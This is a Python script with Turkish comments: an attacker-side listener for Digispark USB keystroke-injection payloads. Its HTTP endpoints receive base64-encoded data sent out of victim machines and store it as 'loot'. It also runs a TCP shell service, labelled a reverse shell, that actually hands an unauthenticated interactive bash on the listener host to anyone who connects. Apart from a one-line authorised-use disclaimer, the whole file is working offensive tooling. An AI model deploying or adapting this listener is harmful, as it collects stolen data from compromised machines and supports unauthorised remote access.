#!/usr/bin/env python3
"""
exfil_server.py — Digispark HID payload'ları için exfil + shell dinleyicisi

Kullanım:
    python3 exfil_server.py --host 0.0.0.0
    python3 exfil_server.py --host 0.0.0.0 --port 8080 --shell-port 4444 --loot ./loot

Uç noktalar:
    POST /u/<id>      body = base64 (text)  -> decode edilip loot'a yazılır
    GET  /u/<id>?d=.. base64 (URL-safe olabilir) -> decode edilip yazılır
    POST /log/<id>    body = düz metin
    GET  /            toplanan dosyaların listesi
    TCP  :shell-port  reverse shell (pty ile bash -i)

Sadece yetkili olduğunuz cihazlarda kullanın.
"""

import argparse
import base64
import binascii
import datetime
import os
import pty
import socket
import socketserver
import sys
import threading
import urllib.parse
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer

LOOT_DIR = "loot"
LOCK = threading.Lock()

BANNER = r"""
 __  _ _ ___ ___ ___   ___
|  \| (_) __/ __| _ \ / _ \ _ _
| | ' | | _| (_ |  _/| (_) | '_|
|_|\__|_|___\___|_|   \___/|_|
 exfil listener | yetkili testler icin
"""


def _now():
    return datetime.datetime.now().strftime("%Y%m%d-%H%M%S")


def _decode_payload(raw: bytes) -> bytes:
    """Gelen gövdeyi çözmeye çalışır: base64 / urlsafe-base64 / düz metin."""
    text = raw.strip()
    if not text:
        return b""
    # URL-encoded olabilir
    if b"%" in text[:64]:
        try:
            text = urllib.parse.unquote_to_bytes(text.decode("latin-1"))
        except Exception:
            pass
    # Padding'i tamamla
    padded = text + b"=" * (-len(text) % 4)
    for decoder in (base64.b64decode, base64.urlsafe_b64decode):
        try:
            out = decoder(padded)
            if out:
                return out
        except (binascii.Error, ValueError):
            continue
    return text  # düz metin kabul et


def _store(ident: str, data: bytes, kind: str) -> str:
    os.makedirs(LOOT_DIR, exist_ok=True)
    safe = "".join(c for c in ident if c.isalnum() or c in "-_.") or "unknown"
    stamp = _now()
    path = os.path.join(LOOT_DIR, f"{safe}_{kind}_{stamp}.bin")
    with LOCK:
        with open(path, "wb") as f:
            f.write(data)
        with open(os.path.join(LOOT_DIR, "index.log"), "a", encoding="utf-8") as idx:
            idx.write(f"{stamp}\t{safe}\t{kind}\t{len(data)}B\t{path}\n")
    return path


class Handler(BaseHTTPRequestHandler):
    server_version = "exfil"
    protocol_version = "HTTP/1.1"

    def log_message(self, fmt, *args):
        sys.stderr.write("[http] %s - %s\n" % (self.address_string(), fmt % args))

    def _ok(self, body: bytes = b"ok"):
        self.send_response(200)
        self.send_header("Content-Type", "text/plain")
        self.send_header("Content-Length", str(len(body)))
        self.end_headers()
        self.wfile.write(body)

    def do_POST(self):
        length = int(self.headers.get("Content-Length") or 0)
        raw = self.rfile.read(length) if length else b""
        self._handle(self.path, raw, kind="post")

    def do_GET(self):
        parsed = urllib.parse.urlsplit(self.path)
        if parsed.path in ("/", "/index"):
            return self._listing()
        qs = urllib.parse.parse_qs(parsed.query)
        raw = (qs.get("d", [""])[0]).encode()
        self._handle(parsed.path, raw, kind="get")

    def _handle(self, path: str, raw: bytes, kind: str):
        ident = path.strip("/").split("/")[-1] or "unknown"
        data = _decode_payload(raw)
        if not data:
            return self._ok(b"empty")
        p = _store(ident, data, kind)
        preview = data[:120].decode("utf-8", "replace").replace("\n", " | ")
        sys.stderr.write(f"[+] {ident}: {len(data)}B -> {p}\n    {preview}\n")
        self._ok(b"ok")

    def _listing(self):
        files = sorted(f for f in os.listdir(LOOT_DIR)) if os.path.isdir(LOOT_DIR) else []
        body = ("<h3>loot</h3><ul>" + "".join(f"<li>{f}</li>" for f in files) + "</ul>").encode()
        self.send_response(200)
        self.send_header("Content-Type", "text/html; charset=utf-8")
        self.send_header("Content-Length", str(len(body)))
        self.end_headers()
        self.wfile.write(body)


class ShellHandler(socketserver.BaseRequestHandler):
    """pty ile etkileşimli bash -i köprüsü."""

    def handle(self):
        sock = self.request
        peer = self.client_address
        print(f"\n[shell] bağlantı: {peer[0]}:{peer[1]}")
        pid, fd = pty.fork()
        if pid == 0:
            os.execvp("bash", ["bash", "-i"])
            os._exit(1)

        sock.settimeout(0.1)
        try:
            while True:
                try:
                    chunk = sock.recv(4096)
                except socket.timeout:
                    chunk = b""
                if chunk:
                    os.write(fd, chunk)
                elif chunk == b"" and self._peer_closed(sock):
                    break
                try:
                    out = os.read(fd, 4096)
                    if out:
                        sock.sendall(out)
                except OSError:
                    break
        except (ConnectionResetError, BrokenPipeError, OSError):
            pass
        finally:
            try:
                os.close(fd)
            except OSError:
                pass
            try:
                os.kill(pid, 9)
            except OSError:
                pass
            print(f"[shell] bağlantı kapandı: {peer[0]}")

    @staticmethod
    def _peer_closed(sock) -> bool:
        try:
            sock.setblocking(False)
            data = sock.recv(1, socket.MSG_PEEK)
            return data == b""
        except BlockingIOError:
            return False
        except OSError:
            return True
        finally:
            try:
                sock.setblocking(True)
            except OSError:
                pass


class ShellServer(socketserver.ThreadingTCPServer):
    allow_reuse_address = True
    daemon_threads = True


def main():
    global LOOT_DIR
    ap = argparse.ArgumentParser()
    ap.add_argument("--host", default="0.0.0.0")
    ap.add_argument("--port", type=int, default=8080, help="HTTP exfil portu")
    ap.add_argument("--shell-port", type=int, default=4444, help="reverse shell portu")
    ap.add_argument("--loot", default="loot", help="toplanan dosyaların klasörü")
    ap.add_argument("--no-shell", action="store_true")
    args = ap.parse_args()

    LOOT_DIR = args.loot
    print(BANNER)
    print(f"[*] HTTP  : http://{args.host}:{args.port}/u/<id>")
    print(f"[*] Loot  : {os.path.abspath(LOOT_DIR)}")

    httpd = ThreadingHTTPServer((args.host, args.port), Handler)
    t = threading.Thread(target=httpd.serve_forever, daemon=True)
    t.start()

    if args.no_shell:
        try:
            t.join()
        except KeyboardInterrupt:
            pass
    else:
        print(f"[*] Shell : {args.host}:{args.shell_port} (bash -i pty)")
        srv = ShellServer((args.host, args.shell_port), ShellHandler)
        try:
            srv.serve_forever()
        except KeyboardInterrupt:
            print("\n[*] kapatılıyor")
        finally:
            srv.shutdown()
            httpd.shutdown()


if __name__ == "__main__":
    main()
